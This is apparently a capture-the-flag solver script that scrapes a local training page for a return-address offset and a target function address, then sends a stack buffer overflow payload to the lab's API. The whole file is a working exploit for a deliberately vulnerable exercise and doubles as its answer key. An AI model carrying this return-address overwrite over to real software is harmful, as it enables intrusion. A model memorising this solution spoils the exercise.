"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import struct
import sys

import requests

url = sys.argv[1]
page = requests.get(url, timeout=10).text
offset = int(re.search(r"offset to the return address is (\d+)", page)[1])
door = int(re.search(r"door\s*</td>\s*<td[^>]*>0x([0-9a-f]+)", page)[1], 16)
payload = b"A" * offset + struct.pack("<Q", door)
print(requests.post(url + "/api/send", json={"hex": payload.hex()}, timeout=10).json())
